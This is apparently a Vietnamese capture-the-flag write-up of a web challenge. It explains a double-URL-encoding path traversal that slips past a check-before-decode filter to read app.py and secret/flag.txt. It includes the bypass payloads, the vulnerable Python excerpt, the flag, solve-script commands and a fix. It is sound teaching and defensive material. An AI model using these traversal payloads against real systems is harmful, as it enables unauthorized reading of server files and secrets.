# Nimbus Internal Docs Write-up

## Thông tin challenge

- Tên bài: `Nimbus Internal Docs - Kiểm tra kho tài liệu`
- Loại: Web
- Flag format: `FCTF{...}`
- Mục tiêu: đọc được tài liệu nội bộ không dành cho người dùng thường và thu thập flag từ service đang chạy.

## 1. Quan sát bề mặt tấn công

Từ đề bài và giao diện web, challenge cho sẵn các endpoint:

- `GET /` - Trang chủ tài liệu
- `GET /kb/<slug>` - Xem bài viết theo slug
- `GET /support/tool?asset=<asset_key>` - Giao diện preview cho bộ phận hỗ trợ
- `GET /support/raw?asset=<asset_key>` - Trả nội dung thuần văn bản

Trang `Support Attachment Preview` có gợi ý quan trọng:

- Chỉ chấp nhận `relative asset key`
- Client cũ có thể gửi `URL-encoded values`
- Có chế độ tương thích `legacy URL-encoded asset keys`

Ngoài ra bài `Billing Service Release Note` còn nhắc:

- `Migrated old archive connector to support legacy URL-encoded asset keys`
- `Security hardening review is still pending for legacy decode compatibility mode`

Điều này gợi ý rất mạnh đến lỗi xử lý path sau khi decode URL.

## 2. Phỏng đoán lỗ hổng

Đề bài nói:

- kiểm tra ban đầu đã đủ chặt
- nhưng vẫn có thể có chênh lệch giữa lúc kiểm tra và lúc sử dụng

Đây là mô tả rất điển hình của `TOCTOU / check-use mismatch` trong xử lý đường dẫn:

1. server kiểm tra chuỗi thô `asset`
2. sau đó server decode chuỗi
3. cuối cùng mới ghép path và mở file

Nếu server kiểm tra trước khi decode, thì chuỗi double-encoded có thể vượt qua kiểm tra rồi mới biến thành `../` ở bước sử dụng thực tế.

## 3. Thử path traversal thông thường

Các payload trực tiếp như:

```text
../flag.txt
..%2fflag.txt
kb/../../flag.txt
```

đều bị chặn với thông báo:

```text
blocked by path policy
```

Như vậy app thực sự có kiểm tra `..`, nhưng mới chỉ kiểm tra ở dữ liệu đầu vào ban đầu.

## 4. Bypass bằng double URL encoding

Ta thử payload:

```text
%252e%252e%252fsecret%252fflag.txt
```

Giải thích:

- `%25` là ký tự `%`
- nên `%252e` sẽ thành `%2e` sau lần decode đầu
- rồi `%2e` mới thành `.` sau lần decode tiếp theo

Luồng biến đổi:

```text
Input gửi đi:
%252e%252e%252fsecret%252fflag.txt

Sau lần decode đầu tiên ở layer request:
%2e%2e%2fsecret%2fflag.txt

Bước check:
không chứa chuỗi ".." nên được phép

Sau lần decode tiếp theo trong ứng dụng:
../secret/flag.txt
```

Nếu thư mục public là `/app/public`, thì:

```text
../secret/flag.txt
```

sẽ trỏ tới:

```text
/app/secret/flag.txt
```

## 5. Xác nhận bằng đọc source code

Sau khi khai thác traversal, có thể đọc được source ứng dụng, ví dụ:

```text
asset=%252e%252e%252fapp.py
```

Nội dung quan trọng trong `app.py`:

```python
def render_asset_preview(raw_asset: str) -> tuple[int, str]:
    # Business rule: legacy sync client sends URL-encoded relative asset keys.
    if raw_asset.startswith("/") or ".." in raw_asset:
        return 403, "blocked by path policy"

    decoded_asset = unquote(raw_asset)
    target_path = os.path.join(PUBLIC_DIR, decoded_asset)

    try:
        with open(target_path, "r", encoding="utf-8") as handle:
            return 200, handle.read()
```

Điểm lỗi nằm ở đây:

1. `raw_asset` bị kiểm tra trước
2. `unquote(raw_asset)` được gọi sau đó
3. path đã decode mới được đem đi `open(...)`

Đây chính là lỗi `double decode path traversal`.

## 6. Lấy flag

Payload cuối cùng:

```text
/support/tool?asset=%252e%252e%252fsecret%252fflag.txt
```

Server trả về:

```text
FCTF{double_decode_path_traversal_3of5}
```

## 7. Flag

```text
FCTF{double_decode_path_traversal_3of5}
```

## 8. Script khai thác

File exploit nằm tại:

- [solve.py](</d:/ctf/iahn/Nimbus Internal Docs/solve.py>)

Chạy:

```powershell
cd "d:\ctf\iahn\Nimbus Internal Docs"
python solve.py
```

Hoặc thay gateway mới:

```powershell
python solve.py --gateway "gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=..."
```

## 9. Cách sửa lỗi

Phía server nên:

1. decode dữ liệu đúng đúng một lần rồi mới kiểm tra
2. chuẩn hóa path bằng `os.path.normpath`
3. dùng đường dẫn tuyệt đối và xác minh file cuối cùng vẫn nằm trong thư mục cho phép
4. từ chối mọi path có thể thoát khỏi `PUBLIC_DIR`

Ví dụ hướng sửa an toàn:

```python
decoded_asset = unquote(raw_asset)
normalized = os.path.normpath(decoded_asset)
target_path = os.path.abspath(os.path.join(PUBLIC_DIR, normalized))

if not target_path.startswith(os.path.abspath(PUBLIC_DIR) + os.sep):
    abort(403)
```

Chỉ kiểm tra chuỗi `".." in input"` là không đủ, đặc biệt khi hệ thống còn hỗ trợ URL decoding cho dữ liệu cũ.
